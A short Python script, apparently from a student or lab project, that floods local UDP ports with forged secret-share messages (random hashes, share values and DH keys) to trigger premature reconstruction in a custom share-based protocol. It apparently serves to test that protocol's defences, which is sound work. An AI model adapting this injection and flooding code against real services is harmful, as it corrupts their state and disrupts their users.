import sys
import time
import socket
import random
import threading

from message import make_share_message


def parse_ports(ports_text):
    ports = []
    for p in ports_text.split(","):
        p = p.strip()
        if not p:
            continue
        ports.append(int(p))
    if not ports:
        raise ValueError("no target ports provided")
    return ports


def random_hash_hex():
    return "".join(random.choice("0123456789abcdef") for _ in range(64))


def random_share_values(length=32):
    return [random.randint(0, 256) for _ in range(length)]


def flood_fake_shares(target_ports, interval, fake_node_prefix):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    attack_round = 0

    print("Attacker started: UDP fake-share injection attack")
    print(f"target ports = {target_ports}")
    print(f"interval = {interval} second(s)")

    while True:
        attack_round += 1
        ephid_hash = random_hash_hex()
        fake_node_id = f"{fake_node_prefix}_{attack_round}"
        fake_dh_pub = random.randint(2, 2_147_483_646)

        # Send k=3 style fake shares quickly to trigger premature reconstruction.
        for share_index in (1, 2, 3):
            share_values = random_share_values(32)
            pkt = make_share_message(
                fake_node_id,
                ephid_hash,
                share_index,
                share_values,
                fake_dh_pub
            )

            for port in target_ports:
                sock.sendto(pkt, ("127.0.0.1", port))

        print(
            f"[round {attack_round}] sent forged shares for hash {ephid_hash[:12]}... "
            f"to ports {target_ports}"
        )
        time.sleep(interval)


def main():
    if len(sys.argv) != 3:
        print("Usage: python Attacker.py [target_ports_comma_separated] [interval_seconds]")
        print("Example: python Attacker.py 5001,5002 1")
        return

    try:
        target_ports = parse_ports(sys.argv[1])
        interval = float(sys.argv[2])
        if interval <= 0:
            raise ValueError("interval must be > 0")
    except ValueError as ex:
        print(f"Error: {ex}")
        return

    attack_thread = threading.Thread(
        target=flood_fake_shares,
        args=(target_ports, interval, "attacker"),
        daemon=True
    )
    attack_thread.start()

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nAttacker stopped.")


if __name__ == "__main__":
    main()
